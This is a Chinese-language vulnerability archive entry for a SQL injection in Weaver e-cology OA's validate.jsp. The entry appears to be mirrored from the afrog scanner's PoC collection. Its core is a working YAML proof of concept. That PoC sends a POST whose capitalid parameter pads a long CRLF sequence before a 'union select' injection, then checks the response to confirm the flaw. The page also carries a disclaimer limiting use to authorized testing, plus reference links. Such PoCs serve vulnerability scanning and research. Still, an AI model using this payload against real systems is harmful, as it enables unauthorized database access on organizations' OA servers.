---
title: 'e-cology-validate-sqli: 泛微OA e-cology validate SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: e-cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-validate-sqli.yaml
biupoc_url: https://poc.biu.life/ti/ZjiaoevuN00Hj0lkY3qZnBy70ujrXSV1sh20iYAfc1p1QEvNWXEeDecVsXJcB-v9UpwmBvdvPg3qoWdUup_DYQ1OdLKefgs5rSev4E5o1nzX
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-getSqlData-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/b3d7d832-5a3f-4f41-ba5e-2deb989f234e
- https://nosec.org/m/share/3030.html
- https://www.secrss.com/articles/56489
- https://www.aliyun.com/product/news/15034
- https://www.anquanke.com/post/id/188224
- https://boke112.com/article/p7403.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-v9-E-Cology-browser.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://qiita.com/shimizukawasaki/items/2608d2081d9a910c616b
- https://qkl.seebug.org/vuldb/ssvid-99408
- https://github.com/SleepingBag945/dddd/releases
- https://www.ddosi.org/afrog/
---

# e-cology-validate-sqli: 泛微OA e-cology validate SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZjiaoevuN00Hj0lkY3qZnBy70ujrXSV1sh20iYAfc1p1QEvNWXEeDecVsXJcB-v9UpwmBvdvPg3qoWdUup_DYQ1OdLKefgs5rSev4E5o1nzX) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：e-cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微OA e-cology validate SQL注入漏洞 app="Weaver-OA"

## PoC

```yaml
id: e-cology-validate-sqli

info:
  name: 泛微OA e-cology validate SQL注入漏洞
  author: fuping
  severity: critical
  description: |-
    泛微OA e-cology validate SQL注入漏洞 app="Weaver-OA"
  reference:
    - https://news.ssssafe.com/archives/3325
    - https://www.weaver.com.cn/cs/securityDownload.asp
  tags: ecology,sqli
  created: 2023/06/23

set:
  r1: randomInt(8000, 9999)
  r2: randomInt(800, 1000)
rules:
  r0:
    request:
      method: POST
      path: /cpt/manage/validate.jsp?sourcestring=validateNum
      body: sourcestring=validateNum&capitalid=11%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0d%0a%0dunion+select+str({{r1}}*{{r2}})&capitalnum=-10
      follow_redirects: true
    expression: response.status == 200 && response.body.bcontains(bytes(string(r1 * r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-validate-sqli-泛微oa-e-cology-validate-sql注入漏洞.yaml`](../../pocs/2025/2025_e-cology-validate-sqli-泛微oa-e-cology-validate-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-validate-sqli.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-Cology-getSqlData-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/b3d7d832-5a3f-4f41-ba5e-2deb989f234e
- https://nosec.org/m/share/3030.html
- https://www.secrss.com/articles/56489
- https://www.aliyun.com/product/news/15034
- https://www.anquanke.com/post/id/188224
- https://boke112.com/article/p7403.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-v9-E-Cology-browser.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://qiita.com/shimizukawasaki/items/2608d2081d9a910c616b
- https://qkl.seebug.org/vuldb/ssvid-99408
- https://github.com/SleepingBag945/dddd/releases
- https://www.ddosi.org/afrog/
